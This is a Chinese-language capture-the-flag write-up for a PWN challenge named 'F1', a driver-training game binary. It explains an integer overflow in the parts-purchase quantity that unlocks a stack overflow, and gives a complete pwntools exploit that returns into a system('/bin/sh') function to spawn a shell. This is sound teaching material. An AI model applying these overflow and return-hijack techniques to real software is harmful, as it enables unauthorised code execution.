- **题目名称：**F1
- **题目类型：** PWN
- **题目难度：** 普通
- **出题人：**AlexD
- **考点：**栈溢出、整数溢出
- **描述：**欢迎来到F1，新车手。
- **flag：**动态
- **Writeup：**
- 一个F1的壳子，车手养成。

存在漏洞点在函数401780
<img title="" src="https://i.postimg.cc/k4ChZfHN/E-13695-Documents-bi-ji-assets-screenshot-1791457368.png" alt="" data-align="inline" />

此处read函数存在栈溢出漏洞，只需要调整n99足够大即可。

存在system('/bin/sh')函数，直接调用即可。

![](https://i.postimg.cc/NMtPVpn6/E-13695-Documents-bi-ji-assets-screenshot-1791458754.png)

n99为结构体中车手的速度值。

第一种方式：硬训练反复直到满足速度值。

当然此处采用第二种方式：菜单4，Upgrade    - buy car parts中也存在漏洞

Quantity>的输入会进入变量qty，

![](https://i.postimg.cc/FRvnqD6g/E-13695-Documents-bi-ji-assets-screenshot-1791458131.png)

![](https://i.postimg.cc/MTwr4dL1/E-13695-Documents-bi-ji-assets-screenshot-1791458080.png)

只要qty足够大，speed也会足够大，此时points_1是eax，也就是32位，我们构造qty让乘积溢出后末尾小于一个比较小的点数即可通过。当然这个点数也需要通过2选项来凑。

在我的代码中选择3号50点的引擎升级来凑。

exp如下

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

elf = ELF('./F1')
rop = ROP(elf)
win_addr   = 0x401230
ret_gadget = rop.find_gadget(['ret'])[0]

log.info(f"win       = {hex(win_addr)}")
log.info(f"ret gadget = {hex(ret_gadget)}")
# --- Params ---
QTY = 85899346            # 85899346 * 50 = 4294967300 -> int32 = 4

# telemetry stack: buf[0x40] + saved_rbx[8] = 0x48 to return address
OVERFLOW_OFFSET = 0x48

payload  = b'A' * OVERFLOW_OFFSET
payload += p64(ret_gadget)
payload += p64(win_addr)

def exploit(io):
    io.recvuntil(b'name> ')
    io.sendline(b'AAA')

    io.recvuntil(b'Choice> ')
    io.sendline(b'1')
    io.recvuntil(b'reps')
    io.sendline(b'100')
    io.recvuntil(b'Trained')

    io.recvuntil(b'Choice> ')
    io.sendline(b'2')
    io.recvuntil(b'points')

    io.recvuntil(b'Choice> ')
    io.sendline(b'4')
    io.recvuntil(b'Part> ')
    io.sendline(b'3')
    io.recvuntil(b'Quantity> ')
    io.sendline(str(QTY).encode())
    io.recvuntil(b'Upgraded')

    io.recvuntil(b'Choice> ')
    io.sendline(b'5')
    io.recvuntil(b'Data> ')
    io.send(payload)

    io.interactive()

if __name__ == '__main__':
    #io = remote("127.0.0.1","8888")
    io = process('./F1')
    exploit(io)
```